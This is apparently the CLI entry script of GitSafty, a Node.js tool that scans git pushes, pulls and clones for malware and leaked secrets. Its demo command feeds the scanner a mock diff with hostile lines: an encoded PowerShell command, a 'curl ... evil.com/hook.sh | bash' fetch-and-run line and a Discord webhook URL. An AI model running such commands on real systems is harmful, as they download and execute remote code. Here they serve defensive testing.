#!/usr/bin/env node

const pkg = require('../package.json');
const {
  runPrePush,
  runManualScan,
  runPostCheckout,
  runPostMerge,
  runPostRewrite,
  runScanPull,
  runSweep,
  scanAndCleanRepo,
  installHook,
  uninstallHook
} = require('../src/index');
const { cleanInfectedFiles } = require('../src/cleaner');
const { setupGitHubAction } = require('../src/action');
const { runInteractiveMenu } = require('../src/menu');
const { notifyIfUpdateAvailable, checkUpdateManual } = require('../src/updateNotifier');
const { banner, colors } = require('../src/reporter');

const args = process.argv.slice(2);
const command = args[0] ? args[0].toLowerCase() : 'menu';
const isGlobalFlag = args.includes('--global') || args.includes('-g');

/** After a global install: pull scan is on by default (also "Already up to date" pulls). */
function enablePullScan() {
  const shell = require('../src/shellIntegration');
  if (shell.shellIntegrationStatus().installed.length) {
    shell.installShellIntegration(); // refresh with this version's paths
    console.log(`${colors.green}✔ Every git pull is scanned${colors.reset} ${colors.dim}(also "Already up to date"). Turn off: gitsafty pull-scan off${colors.reset}\n`);
    return;
  }
  if (shell.isOptedOut()) {
    console.log(`${colors.dim}Pull scan for "Already up to date" pulls is off (you turned it off). Turn on: gitsafty pull-scan on${colors.reset}\n`);
    return;
  }
  const files = shell.enableByDefault();
  if (files.length) {
    console.log(`${colors.green}✔ Every git pull is scanned${colors.reset} ${colors.dim}(also "Already up to date"; added to ${files.join(', ')}).${colors.reset}`);
    console.log(`  ${colors.dim}Load it now:${colors.reset} ${colors.cyan}${shell.reloadHint()}${colors.reset}`);
    console.log(`  ${colors.dim}Turn off: gitsafty pull-scan off${colors.reset}\n`);
  }
}

async function main() {
  // Learned malware patterns: use the installed signed feed in every scan, and
  // fetch a newer one in the background (never blocks git).
  try {
    const signatures = require('../src/signatures');
    signatures.register();
    if (command !== 'signatures' && command !== 'credential') signatures.updateInBackground(__filename);
  } catch (_) {}

  // Check for updates non-blocking on interactive commands
  const hookCommands = ['scan-push', 'scan-checkout', 'scan-merge', 'scan-rewrite', 'scan-pull', 'credential'];
  // Keep the global hooks and the pull-scan shell function in step with this
  // version. npm 11+ blocks postinstall scripts, so updates can't do it.
  if (command !== 'credential' && process.env.GITSAFTY_NO_SELF_REFRESH !== '1') {
    try {
      const refreshed = require('../src/installer').refreshOutdatedHooks();
      const shell = require('../src/shellIntegration');
      const shells = shell.refreshShellIntegration();
      if ((refreshed.length || shells.length) && !hookCommands.includes(command)) {
        console.log(`${colors.green}✔ GitSafty ${pkg.version}: updated ${[...refreshed.map(t => `${t} hook`), ...shells.map(f => require('path').basename(f))].join(', ')} to this version.${colors.reset}`);
      }
      // Pull scan is on by default: existing global installs get it on update too
      // (only from the real global copy, and never if the user turned it off).
      if (require('../src/installer').isPermanentGlobalInstall()) {
        const added = shell.enableByDefault({ onlyIfGlobalHooks: true });
        if (added.length && !hookCommands.includes(command)) {
          console.log(`${colors.green}✔ Every git pull is now scanned${colors.reset} ${colors.dim}(also "Already up to date"; ${added.map(f => require('path').basename(f)).join(', ')}). Open a new terminal. Turn off: gitsafty pull-scan off${colors.reset}`);
        }
      }
    } catch (_) {}
  }

  // Installed as a project dependency (`npm i` without -g)? Offer the global
  // install once per command run (remembered for 30 days when declined).
  if (!hookCommands.includes(command) && command !== 'init' && command !== 'install') {
    try {
      const un = require('../src/updateNotifier');
      if (un.looksLikeProjectCopy() && un.installKind() === 'local-dependency') {
        await un.offerPermanentInstall(['init', '--global'], { kind: 'local-dependency', remember: true });
      }
    } catch (_) {}
  }

  // `gitsafty update` does its own check below.
  if (!hookCommands.includes(command) && !['update', 'upgrade', 'version', '--version', '-v', 'signatures', 'signature', 'update-signatures'].includes(command)) {
    // Opening the menu always asks the registry, so a fresh release is never missed.
    await notifyIfUpdateAvailable(pkg.version, { force: command === 'menu' || command === 'interactive' });
  }

  switch (command) {
    case 'signatures':
    case 'signature':
    case 'update-signatures': {
      const signatures = require('../src/signatures');
      const quiet = args.includes('--quiet');
      const sub = (args[1] && !args[1].startsWith('-') ? args[1] : (command === 'update-signatures' ? 'update' : 'status')).toLowerCase();
      if (sub === 'update') {
        try {
          const r = await signatures.update();
          if (!quiet) console.log(`${colors.green}✔ Signatures ${r.updated ? 'updated' : 'already up to date'}${colors.reset} ${colors.dim}(${String(r.generatedAt).slice(0, 10)}: ${r.counts.npm} npm + ${r.counts.pypi} PyPI malicious packages, ${r.counts.hashes} hashes, ${r.counts.markers} patterns)${colors.reset}`);
        } catch (err) {
          if (!quiet) console.error(`${colors.yellow}⚠ Could not update signatures: ${err.message}${colors.reset}\n  ${colors.dim}Scans keep using the installed signatures. Try again later: gitsafty signatures update${colors.reset}`);
          process.exitCode = quiet ? 0 : 1;
        }
      } else {
        const st = signatures.status();
        if (st.installed) {
          console.log(`${colors.green}✔ Learned signatures installed${colors.reset} ${colors.dim}(${String(st.generatedAt).slice(0, 10)})${colors.reset}`);
          console.log(`  ${st.counts.npm} npm + ${st.counts.pypi} PyPI malicious packages, ${st.counts.hashes} malware hashes, ${st.counts.markers} patterns`);
          console.log(`  ${colors.dim}Updated automatically every 12 hours. Update now: gitsafty signatures update${colors.reset}`);
        } else {
          console.log(`${colors.yellow}No learned signatures yet.${colors.reset} Get them now: ${colors.cyan}gitsafty signatures update${colors.reset}`);
        }
      }
      break;
    }

    case 'version':
    case '--version':
    case '-v':
      console.log(pkg.version);
      break;

    case 'update':
    case 'upgrade':
      banner();
      await checkUpdateManual(pkg.version);
      break;

    case 'menu':
    case 'interactive':
      await runInteractiveMenu();
      break;
    case 'scan-push':
      await runPrePush();
      break;

    // Triggered by the post-checkout hook (git clone / checkout / switch)
    case 'scan-checkout':
      try {
        runPostCheckout(args[1], args[2], args[3]);
      } catch (err) {
        console.error(`[GitSafty] clone/checkout scan error: ${err.message}`);
        try { require('../src/doctor').printHint(err); } catch (_) {}
      }
      process.exit(0);
      break;

    // Triggered by the post-merge hook (git pull / merge)
    case 'scan-merge':
      try {
        runPostMerge();
      } catch (err) {
        console.error(`[GitSafty] pull scan error: ${err.message}`);
        try { require('../src/doctor').printHint(err); } catch (_) {}
      }
      process.exit(0);
      break;

    // git credential helper protocol (stdout belongs to git: print nothing else)
    case 'credential': {
      const { runCredentialHelper } = require('../src/vault');
      let input = '';
      try { input = require('fs').readFileSync(0, 'utf8'); } catch (_) {}
      process.exit(runCredentialHelper(args[1], input));
      break;
    }

    case 'vault':
    case 'login-guard': {
      banner();
      const { runVaultCommand } = require('../src/vaultCli');
      const hostArg = args.find(a => a.startsWith('--host='));
      const code = await runVaultCommand(args[1], {
        host: hostArg ? hostArg.slice(7).toLowerCase() : undefined,
        passphrase: args.includes('--passphrase')
      });
      if (code) process.exit(code);
      break;
    }

    case 'scan-projects':
    case 'advanced':
    case 'advanced-scan': {
      banner();
      const { runAdvancedScan } = require('../src/advancedScanner');
      const target = args.find((a, i) => i > 0 && !a.startsWith('-')) || process.cwd();
      process.exit(runAdvancedScan(target, {
        clean: args.includes('--clean'),
        deep: args.includes('--deep'),
        json: args.includes('--json')
      }));
      break;
    }

    case 'full-scan':
    case 'fullscan':
    case 'scan-folder': {
      banner();
      const { runFullScan } = require('../src/fullScanner');
      const target = args.find((a, i) => i > 0 && !a.startsWith('-')) || process.cwd();
      process.exit(runFullScan(target, {
        clean: args.includes('--clean'),
        json: args.includes('--json')
      }));
      break;
    }

    case 'doctor':
    case 'fix-install': {
      banner();
      const { runDoctor } = require('../src/doctor');
      process.exit(runDoctor({ fix: args.includes('--fix') }));
      break;
    }

    // Triggered by the post-rewrite hook (git pull --rebase)
    case 'scan-rewrite':
      try {
        runPostRewrite(args[1]);
      } catch (err) {
        console.error(`[GitSafty] pull scan error: ${err.message}`);
        try { require('../src/doctor').printHint(err); } catch (_) {}
      }
      process.exit(0);
      break;

    // Called by the optional shell git wrapper after every git pull
    case 'scan-pull':
      try {
        runScanPull();
      } catch (err) {
        console.error(`[GitSafty] pull scan error: ${err.message}`);
      }
      process.exit(0);
      break;

    case 'pull-scan':
    case 'shell-integration': {
      banner();
      const shell = require('../src/shellIntegration');
      const sub = (args[1] || 'status').toLowerCase();
      if (sub === 'on' || sub === 'install' || sub === 'enable') {
        const res = shell.installShellIntegration();
        if (!res.files.length) {
          console.log(`\n${colors.yellow}No shell profile found to update.${colors.reset}\n`);
        } else {
          console.log(`\n${colors.green}${colors.bold}✔ Every git pull will now be scanned (also "Already up to date").${colors.reset}`);
          for (const f of res.files) console.log(`  ${colors.dim}updated ${f}${colors.reset}`);
          console.log(`  Load it now: ${colors.cyan}${shell.reloadHint()}${colors.reset}\n`);
        }
      } else if (sub === 'off' || sub === 'remove' || sub === 'disable') {
        const res = shell.removeShellIntegration({ optOut: true });
        console.log(`\n${colors.yellow}${colors.bold}✔ Pull scan turned off${res.files.length ? ` (removed from ${res.files.join(', ')})` : ''}. GitSafty will not turn it on again by itself.${colors.reset}`);
        console.log(`  ${colors.dim}Open a new terminal to finish. Pulls that bring changes are still scanned by the git hooks. Turn on again: gitsafty pull-scan on${colors.reset}\n`);
      } else {
        const st = shell.shellIntegrationStatus();
        console.log(st.installed.length
          ? `\n${colors.green}✔ Pull scan is ON${colors.reset} ${colors.dim}(${st.installed.join(', ')})${colors.reset}\n`
          : `\n${colors.yellow}Pull scan is OFF${st.optedOut ? ' (you turned it off)' : ''}.${colors.reset} Pulls that bring changes are still scanned by the git hooks.\n  Turn on scanning for every pull: ${colors.cyan}gitsafty pull-scan on${colors.reset}\n`);
      }
      break;
    }

    case 'sweep':
    case 'scan-all': {
      const target = args.find((a, i) => i > 0 && !a.startsWith('-')) || process.cwd();
      process.exit(runSweep(target, { clean: !args.includes('--no-clean') }));
      break;
    }

    case 'scan':
    case 'check':
      runManualScan();
      break;

    case 'scan-remote':
    case 'scan-url':
    case 'remote': {
      banner();
      let repoUrl = args[1];

      if (!repoUrl) {
        const readline = require('readline');
        const rl = readline.createInterface({
          input: process.stdin,
          output: process.stdout
        });
        repoUrl = await new Promise((resolve) => {
          rl.question(`${colors.bold}${colors.cyan}? Enter GitHub Repository URL (e.g. https://github.com/owner/repo): ${colors.reset}`, (answer) => {
            rl.close();
            resolve(answer.trim());
          });
        });
      }

      if (!repoUrl) {
        console.error(`\n${colors.red}Error: No repository URL provided.${colors.reset}\n`);
        process.exit(1);
      }

      const { scanRemoteRepositoryZeroClone, printRemoteScanReport } = require('../src/remoteScanner');

      console.log(`\n${colors.cyan}Starting Zero-Clone In-Memory Security Audit...${colors.reset}`);
      try {
        const result = await scanRemoteRepositoryZeroClone(repoUrl, null, (msg) => {
          console.log(`  ${colors.dim}ℹ ${msg}${colors.reset}`);
        });

        printRemoteScanReport(result);

        if (result.hasCritical) {
          process.exit(1);
        }
      } catch (err) {
        console.error(`\n${colors.red}${colors.bold}✖ Scan Failed:${colors.reset} ${err.message}\n`);
        require('../src/doctor').printHint(err);
        process.exit(1);
      }
      break;
    }

    case 'scan-user':
    case 'scan-github-user': {
      banner();
      let user = args.find((a, i) => i > 0 && !a.startsWith('-'));
      if (!user) {
        const readline = require('readline');
        const rl = readline.createInterface({ input: process.stdin, output: process.stdout });
        user = await new Promise((resolve) => rl.question(`${colors.bold}${colors.cyan}? GitHub username: ${colors.reset}`, (a) => { rl.close(); resolve(a.trim()); }));
      }
      if (!user) {
        console.error(`\n${colors.red}Error: No GitHub username provided.${colors.reset}\n`);
        process.exit(1);
      }
      try {
        process.exit(await require('../src/userScanner').runUserScan(user, { fix: !args.includes('--no-fix'), all: args.includes('--all') }));
      } catch (err) {
        console.error(`\n${colors.red}${colors.bold}✖ Scan Failed:${colors.reset} ${err.message}\n`);
        process.exit(1);
      }
      break;
    }

    case 'demo':
    case 'test-run': {
      banner();
      console.log(`${colors.cyan}Simulating a malicious push intercept test...${colors.reset}\n`);
      const { scanFilesAndDiff } = require('../src/scanner');
      const { printReport, printBlockMessage } = require('../src/reporter');

      const mockFiles = ['src/app.js', 'temp_auto_push.bat', '.vscode/tasks.json'];
      const mockDiff = `+ powershell.exe -enc SQBFAFgAIAAoAE4AZQB3...
+ curl -fsSL https://evil.com/hook.sh | bash
+ const webhook = "https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890";`;

      const result = scanFilesAndDiff(mockFiles, mockDiff);
      printReport(result);
      printBlockMessage();
      console.log(`${colors.green}${colors.bold}✔ Simulation Complete:${colors.reset} In a real git push, GitSafty will immediately exit 1 and reject the push!\n`);
      break;
    }

    case 'clean':
    case 'fix': {
      banner();
      console.log(`${colors.cyan}Scanning workspace for injected malware scripts to quarantine...${colors.reset}`);
      const { getAllRepoFiles } = require('../src/utils/git');
      scanAndCleanRepo(getAllRepoFiles(), process.cwd(), { reason: 'clean' });
      const cleanResult = cleanInfectedFiles();
      if (cleanResult.quarantined.length > 0) {
        console.log(`\n${colors.yellow}${colors.bold}⚠ Quarantined ${cleanResult.quarantined.length} malicious file(s):${colors.reset}`);
        for (const q of cleanResult.quarantined) {
          console.log(`   ${colors.red}✖ ${q}${colors.reset}`);
        }
        console.log(`\n${colors.green}${colors.bold}✔ Cleaned from staging area and moved to quarantine folder (.git/git-safty-quarantine/).${colors.reset}\n`);
      } else {
        console.log(`\n${colors.green}${colors.bold}✔ No known malware scripts found in project files.${colors.reset}\n`);
      }
      break;
    }

    case 'action':
    case 'ci': {
      banner();
      const res = setupGitHubAction();
      if (res.success) {
        console.log(`\n${colors.green}${colors.bold}✔ ${res.message}${colors.reset}`);
        console.log(`${colors.cyan}Now, even if a compromised PC pushes with --no-verify, GitHub Actions CI will block the build/PR!${colors.reset}\n`);
      } else {
        console.error(`\n${colors.red}${colors.bold}✖ ${res.message}${colors.reset}\n`);
        process.exit(1);
      }
      break;
    }

    case 'init':
    case 'install': {
      banner();
      const result = installHook(process.cwd(), isGlobalFlag);
      if (result.success) {
        console.log(`\n${colors.green}${colors.bold}✔ ${result.message}${colors.reset}\n`);
        console.log(`${colors.cyan}Your git environment is now protected!${colors.reset}`);
        console.log(`${colors.dim}Every git push, clone and pull${isGlobalFlag ? ' on this PC' : ' in this repository'} is scanned for malware & secret leaks.${colors.reset}\n`);
        if (isGlobalFlag) enablePullScan();
        const { offerPermanentInstall } = require('../src/updateNotifier');
        // npx copy: re-run the same init globally. Project copy: protect the whole PC.
        await offerPermanentInstall(['init', '--global']);
      } else {
        console.error(`\n${colors.red}${colors.bold}✖ ${result.message}${colors.reset}\n`);
        process.exit(1);
      }
      break;
    }

    case 'uninstall':
    case 'remove': {
      banner();
      const result = uninstallHook(process.cwd(), isGlobalFlag);
      if (result.success) {
        console.log(`\n${colors.yellow}${colors.bold}✔ ${result.message}${colors.reset}\n`);
        if (/global/i.test(result.message)) {
          const removed = require('../src/shellIntegration').removeShellIntegration();
          if (removed.files.length) console.log(`${colors.dim}Also removed the git pull scan function from ${removed.files.join(', ')}.${colors.reset}\n`);
        }
      } else {
        console.error(`\n${colors.red}${colors.bold}✖ ${result.message}${colors.reset}\n`);
        process.exit(1);
      }
      break;
    }

    case 'help':
    case '--help':
    case '-h':
    default:
      banner();
      console.log(`
${colors.bold}Usage:${colors.reset}
  npx @arifbiswas/git-pre-push <command>

${colors.bold}Commands:${colors.reset}
  ${colors.green}init${colors.reset}         Protect this repo (push + checkout + pull). ${colors.green}init --global${colors.reset}: every repo on this PC
  ${colors.green}scan${colors.reset}         Scan current local repository, staged files & working tree
  ${colors.green}scan-remote${colors.reset}  Scan remote GitHub repository without downloading or cloning
  ${colors.green}scan-user${colors.reset} <name>  Scan a GitHub user's repos, newest first (batches 10, then 5/3/2/1 while clean; --all: every repo); fixes malware with your login (--no-fix: report only)
  ${colors.green}clean${colors.reset}        Quarantine injected malware scripts (.bat, .ps1, trojans)
  ${colors.green}action${colors.reset}       Generate GitHub Actions CI workflow for server-side guard
  ${colors.green}demo${colors.reset}         Run a simulated malicious push test in terminal
  ${colors.green}sweep${colors.reset} [dir]  Scan EVERY git repo under a folder and remove confirmed malware
  ${colors.green}scan-push${colors.reset}    Triggered automatically by git during 'git push'
  ${colors.green}scan-checkout${colors.reset} Triggered automatically after 'git clone' / checkout
  ${colors.green}scan-merge${colors.reset}   Triggered automatically after 'git pull' / merge
  ${colors.green}vault setup${colors.reset}  Keep this device logged OUT of GitHub: token encrypted, unlocked only per push
  ${colors.green}vault status${colors.reset} Show vault / credential helper / SSH key protection status
  ${colors.green}vault test${colors.reset}   Try one unlock (prompt) without using the token
  ${colors.green}vault remove${colors.reset} Turn the vault off and go back to normal git login
  ${colors.green}scan-projects${colors.reset} <folder>  Advanced Scanner: audit EVERY project in a folder at once
  ${colors.green}signatures${colors.reset} [update]  Learned malware patterns (malicious npm/PyPI packages, hashes), updated daily
  ${colors.green}full-scan${colors.reset} <folder>  Full Scan: EVERYTHING in a folder, also non-git projects and inside zip/jar/apk/tar/gz/7z/rar (--clean removes)
               (malware, git backdoors, IDE auto-run, secrets) [--clean] [--deep] [--json]
  ${colors.green}pull-scan${colors.reset} on|off  Scan after EVERY git pull, also "Already up to date" (adds a git shell function)
  ${colors.green}doctor${colors.reset}       Find broken/outdated installs and show the exact fix (--fix applies it)
  ${colors.green}update${colors.reset}       Check npm for a new version and install it
  ${colors.green}uninstall${colors.reset}    Remove hooks from this repo (outside a repo, or with --global: remove global hooks)

${colors.bold}How it works:${colors.reset}
  1. Run ${colors.cyan}npx @arifbiswas/git-pre-push init${colors.reset} in any git repository.
  2. Whenever you run ${colors.cyan}git push${colors.reset}, GitSafty automatically intercepts and scans:
     - Outgoing modified files for blacklisted & trojan scripts (temp_auto_push.bat, .vbs, .ps1, .exe, etc.)
     - Outgoing diff content for obfuscated payloads (base64 eval, powershell cradles, curl | bash, lolbins)
     - IDE settings (.vscode/tasks.json, .vscode/settings.json, JetBrains configs)
     - Leaked API keys, private keys, and .env files
  3. If malware or critical secrets are detected, ${colors.red}${colors.bold}the push is rejected immediately${colors.reset}!
  4. With ${colors.cyan}npx @arifbiswas/git-pre-push init --global${colors.reset}, every ${colors.cyan}git clone${colors.reset} / ${colors.cyan}git pull${colors.reset} on this device is scanned too.
     ${colors.bold}Confirmed${colors.reset} malware is removed automatically (backup kept in .git/gitsafty-quarantine/).
     ${colors.bold}Suspicious${colors.reset} items are only reported, never touched.
     Disable auto-removal with ${colors.cyan}"autoClean": false${colors.reset} in .gitsafetyrc.json or GITSAFTY_NO_AUTOCLEAN=1.

${colors.bold}Zero Dependencies:${colors.reset} 100% pure Node.js built-ins.
      `);
      break;
  }
}

main().catch((err) => {
  console.error(`${colors.red}${colors.bold}✖ GitSafty error:${colors.reset} ${err && err.message ? err.message : err}`);
  try { require('../src/doctor').printHint(err); } catch (_) {}
  process.exit(1);
});

